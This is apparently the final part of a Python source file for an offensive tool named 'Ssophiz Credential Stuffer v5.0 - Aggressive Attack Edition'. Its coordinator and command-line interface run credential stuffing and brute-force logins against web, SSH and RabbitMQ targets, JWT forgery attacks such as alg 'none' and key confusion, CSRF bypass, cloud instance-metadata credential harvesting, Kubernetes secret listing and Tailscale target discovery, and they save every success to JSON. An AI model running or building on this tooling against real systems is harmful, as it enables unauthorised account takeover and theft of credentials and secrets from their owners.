            results.append(outcome)
            log(f"[{'+' if outcome['success'] else '-'}] manipulate+key-confusion: "
                f"{'ACCEPTED' if outcome['success'] else 'rejected'}"
                f"{' via ' + outcome['variant'] if outcome.get('variant') else ''}", args.verbose)
    return results


def run_session_attacks(args, targets: List[str]) -> List[Dict]:
    """Session attacks (v5.0): cookie extraction, cookie flag analysis, CSRF bypass"""
    from session_attacks import SessionAttacker
    attacker = SessionAttacker(timeout=DEFAULT_TIMEOUT)

    results = []
    for target in targets:
        extracted = attacker.extract_cookies(target)
        analysis = attacker.analyze_cookie_security(extracted.get('cookies', {}))
        results.append({
            'url': target,
            'method': 'session_cookies',
            'cookies': extracted.get('cookies', {}),
            'csrf_token': extracted.get('csrf_token'),
            'issues': analysis['security_issues'],
            'success': bool(analysis['security_issues']),
            'timestamp': datetime.now().isoformat()
        })
        log(f"[{'+' if analysis['security_issues'] else '-'}] {target}: {len(extracted.get('cookies', {}))} cookies, "
            f"{len(analysis['security_issues'])} flag issues", args.verbose)

    if args.csrf_bypass:
        bypass = attacker.csrf_bypass(args.target, args.session_cookie)
        results.append({
            'url': args.target,
            'method': 'csrf_bypass',
            'attempts': bypass['bypass_attempts'],
            'success': bypass['success'],
            'timestamp': datetime.now().isoformat()
        })
        log(f"[{'+' if bypass['success'] else '-'}] CSRF bypass on {args.target}: "
            f"{[a['method'] for a in bypass['bypass_attempts'] if a['success']] or 'none worked'}", args.verbose)
    return results


def run_cloud_attacks(args) -> List[Dict]:
    """Cloud credential checks (v5.0): which credential variables are set, and instance metadata.
    Variable values are never written to the results, only their names."""
    from cloud_attacks import CloudAttacker
    attacker = CloudAttacker(timeout=DEFAULT_TIMEOUT)

    found = {}
    for provider, variables in attacker.scan_env_vars().items():
        present = [name for name, value in variables.items() if value]
        if present:
            found[provider] = present

    metadata = attacker.extract_metadata(args.provider)
    return [
        {
            'method': 'cloud_env_vars',
            'found': found,
            'success': bool(found),
            'timestamp': datetime.now().isoformat()
        },
        {
            'method': 'cloud_metadata',
            'provider': args.provider,
            'metadata': metadata.get('metadata'),
            'credentials_found': bool(metadata.get('credentials')),
            'errors': metadata.get('errors'),
            'success': bool(metadata.get('credentials')),
            'timestamp': datetime.now().isoformat()
        }
    ]


def run_k8s_attacks(args) -> List[Dict]:
    """Kubernetes secret listing (v5.0) through the local kubeconfig"""
    from k8s_attacks import K8sAttacker
    attacker = K8sAttacker(timeout=DEFAULT_TIMEOUT)
    secrets = attacker.list_secrets(args.namespace)
    return [{
        'method': 'k8s_secrets',
        'namespace': args.namespace,
        'total': secrets.get('total', 0),
        'secrets': secrets.get('secrets'),
        'errors': secrets.get('errors'),
        'success': secrets.get('total', 0) > 0,
        'timestamp': datetime.now().isoformat()
    }]


# ============================================================================
# MAIN ATTACK COORDINATOR
# ============================================================================

class AttackCoordinator:
    """Coordinate multiple attack modes"""
    
    def __init__(self, workers: int = DEFAULT_WORKERS, timeout: int = DEFAULT_TIMEOUT, 
                 verbose: bool = True, delay: float = 0):
        self.workers = workers
        self.timeout = timeout
        self.verbose = verbose
        self.delay = delay
        self.results = []
        self.attempts = 0
    
    def run_aggressive_web(self, targets: List[str], credentials: List[Tuple[str, str]],
                          api_keys: List[str] = None) -> List[Dict]:
        """Run aggressive web attack with API keys, Basic Auth, and endpoint discovery"""
        log(f"Starting aggressive web attack on {len(targets)} targets...", self.verbose)
        
        attacker = AggressiveWebAttacker(timeout=self.timeout, verbose=self.verbose)
        all_results = []
        
        for target in targets:
            # Normalize URL
            if not target.startswith('http'):
                target = f'http://{target}'
            
            log(f"\n[*] Attacking: {target}", self.verbose)
            
            # 1. Discover endpoints
            endpoints = attacker.discover_endpoints(target)
            
            # 2. Test API keys
            if api_keys:
                api_results = attacker.test_api_key_endpoints(target, api_keys)
                all_results.extend(api_results)
            
            # 3. Test Basic Auth
            for user, pwd in credentials:
                success, msg = attacker.test_basic_auth(target, user, pwd)
                if success:
                    all_results.append({
                        'url': target,
                        'username': user,
                        'method': 'basic_auth',
                        'message': msg,
                        'timestamp': datetime.now().isoformat()
                    })
                    log(f"[+] BASIC AUTH SUCCESS: {user}@{target} - {msg}", self.verbose)
            
            # 4. Brute force login
            login_results = attacker.brute_force_login(target, credentials)
            all_results.extend(login_results)
            
            if self.delay > 0:
                time.sleep(self.delay)
        
        self.attempts = attacker.request_count
        return all_results
    
    def run_rabbitmq_attack(self, targets: List[str], credentials: List[Tuple[str, str]] = None) -> List[Dict]:
        """Run RabbitMQ attack"""
        log(f"Starting RabbitMQ attack on {len(targets)} targets...", self.verbose)
        
        attacker = RabbitMQAttacker(verbose=self.verbose)
        all_results = []
        
        for target in targets:
            # Extract host and port
            if ':' in target:
                host, port = target.rsplit(':', 1)
                port = int(port) if port.isdigit() else 15672
            else:
                host = target
                port = 15672
            
            results = attacker.attack(host, port, credentials)
            all_results.extend(results)
        
        return all_results


# ============================================================================
# MAIN FUNCTION
# ============================================================================

def main():
    parser = argparse.ArgumentParser(description=f'Ssophiz Credential Stuffer v{VERSION}')
    
    # General options
    parser.add_argument('--target', type=str, help='Single target URL or IP')
    parser.add_argument('--targets', type=str, help='File with one target per line')
    parser.add_argument('--creds', type=str, help='Credentials file (user:password format)')
    parser.add_argument('--api-keys', type=str, help='API keys file (one per line)')
    parser.add_argument('--mode', type=str, default='auto', 
                       choices=['web', 'ssh', 'aggressive', 'rabbitmq', 'jwt', 'session', 'cloud', 'k8s', 'supply-chain', 'tailscale', 'auto'],
                       help='Attack mode (default: auto)')
    parser.add_argument('-w', '--workers', type=int, default=DEFAULT_WORKERS, help='Concurrent workers')
    parser.add_argument('-o', '--output', type=str, default='results.json', help='Output JSON file')
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')
    parser.add_argument('--delay', type=float, default=0, help='Delay between attempts')
    # JWT mode options (v5.0): --target is a URL that requires the token
    parser.add_argument('--token', type=str, help='JWT to attack')
    parser.add_argument('--tokens-from', type=str, help='Results JSON of an earlier web attack: attack every captured token')
    parser.add_argument('--attack', type=str, help='JWT attacks: none, manipulate, crack, key-confusion, jwk (comma-separated, default: all)')
    parser.add_argument('--wordlist', type=str, help='Wordlist for JWT secret cracking')
    parser.add_argument('--public-key', type=str, help='RSA public key (PEM string or file) for key confusion')
    parser.add_argument('--set-claim', action='append', default=[], metavar='KEY=VALUE',
                        help='JWT claim to set, dotted paths allowed (repeatable)')

    # Session / cloud / k8s mode options (v5.0)
    parser.add_argument('--session-cookie', type=str, help='Session cookie header for the CSRF bypass test')
    parser.add_argument('--csrf-bypass', action='store_true', help='Test CSRF token bypass on --target')
    parser.add_argument('--provider', type=str, default='aws', help='Cloud metadata provider: aws, gcp, azure')
    parser.add_argument('--namespace', type=str, default='default', help='Kubernetes namespace')
    
    # Web mode options
    parser.add_argument('--username-field', type=str, default='username', help='Username field name')
    parser.add_argument('--password-field', type=str, default='password', help='Password field name')
    parser.add_argument('--success-indicators', type=str, help='Success indicators (comma-separated)')
    parser.add_argument('--failure-indicators', type=str, help='Failure indicators (comma-separated)')
    parser.add_argument('--cookie-name', type=str, help='Cookie name to check for successful login (e.g., finance31)')
    
    # SSH mode options
    parser.add_argument('--keys', type=str, help='Directory with PEM key files')
    parser.add_argument('--users', type=str, default='root', help='Usernames to try (comma-separated)')
    parser.add_argument('--passwords', type=str, help='Password file')
    parser.add_argument('--port', type=int, default=22, help='SSH port')
    
    # Supply chain options
    parser.add_argument('--cloud-provider', type=str, default='ncp', help='Cloud provider')
    parser.add_argument('--api-key', type=str, help='API key for cloud provider')
    parser.add_argument('--max-targets', type=int, default=100, help='Max targets to discover')
    
    args = parser.parse_args()
    
    # Load targets
    targets = []
    if args.target:
        targets = [args.target]
    if args.targets:
        targets.extend(load_file_lines(args.targets))
    
    # Load credentials
    credentials = []
    if args.creds:
        for line in load_file_lines(args.creds):
            if ':' in line:
                user, pwd = line.rsplit(':', 1)
                credentials.append((user.strip(), pwd.strip()))
    
    # Load API keys
    api_keys = []
    if args.api_keys:
        api_keys = load_file_lines(args.api_keys)
    
    print(f"\n{'='*60}")
    print(f"Ssophiz Credential Stuffer v{VERSION} - Aggressive Attack Edition")
    print(f"{'='*60}")
    print(f"Mode: {args.mode}")
    print(f"Targets: {len(targets)}")
    print(f"Credentials: {len(credentials)}")
    print(f"API Keys: {len(api_keys)}")
    print(f"Workers: {args.workers}")
    print(f"{'='*60}\n")
    
    # Run attack
    coordinator = AttackCoordinator(workers=args.workers, timeout=DEFAULT_TIMEOUT, 
                                    verbose=args.verbose, delay=args.delay)
    
    start_time = datetime.now()
    results = []
    
    attempts_total = 0
    if args.mode in ['web', 'aggressive', 'auto'] and targets and credentials:
        if args.mode == 'aggressive':
            results = coordinator.run_aggressive_web(targets, credentials, api_keys)
            attempts_total = coordinator.attempts
        else:
            # Traditional web attack
            tester = ConcurrentWebTester(verbose=args.verbose, workers=args.workers)
            for target in targets:
                successes, attempts = tester.test_many(
                    target, credentials,
                    username_field=args.username_field, password_field=args.password_field,
                    success_indicators=args.success_indicators.split(',') if args.success_indicators else None,
                    failure_indicators=args.failure_indicators.split(',') if args.failure_indicators else None,
                    cookie_name=args.cookie_name)
                results.extend(successes)
                attempts_total += attempts
    
    elif args.mode == 'rabbitmq' and targets:
        results = coordinator.run_rabbitmq_attack(targets, credentials)
    
    elif args.mode == 'jwt' and (args.token or args.tokens_from):
        results = run_jwt_attacks(args)

    elif args.mode == 'session' and targets:
        results = run_session_attacks(args, targets)

    elif args.mode == 'cloud':
        results = run_cloud_attacks(args)

    elif args.mode == 'k8s':
        results = run_k8s_attacks(args)

    elif args.mode == 'supply-chain':
        scanner = SupplyChainScanner(cloud_provider=args.cloud_provider, 
                                    api_key=args.api_key, verbose=args.verbose)
        results = scanner.discover_from_cloud(args.max_targets)
    
    elif args.mode == 'tailscale':
        scanner = TailscaleScanner(api_key=args.api_key, verbose=args.verbose)
        results = scanner.scan_tailnet()
    
    end_time = datetime.now()
    
    attempts_total = attempts_total or len(results)
    total_seconds = max((end_time - start_time).total_seconds(), 1e-6)
    for r in results:
        r.setdefault('success', True)  # web/aggressive results only ever hold successes

    # Save results
    output = {
        'session_id': datetime.now().strftime("%Y%m%d_%H%M%S"),
        'start_time': start_time.isoformat(),
        'end_time': end_time.isoformat(),
        'duration': str(end_time - start_time),
        'statistics': {
            'total_attempts': attempts_total,
            'successful': len([r for r in results if r.get('success', False)]),
            'attempts_per_second': round(attempts_total / total_seconds, 1),
        },
        'results': results
    }
    
    save_json(output, args.output)
    print(f"\n[+] Results saved to: {args.output}")
    print(f"[+] Total results: {len(results)}")
    print(f"[+] Attempts: {attempts_total} ({round(attempts_total / total_seconds, 1)}/s), successful: "
          f"{len([r for r in results if r.get('success', False)])}")
    print(f"[+] Duration: {end_time - start_time}")


if __name__ == '__main__':
    main()
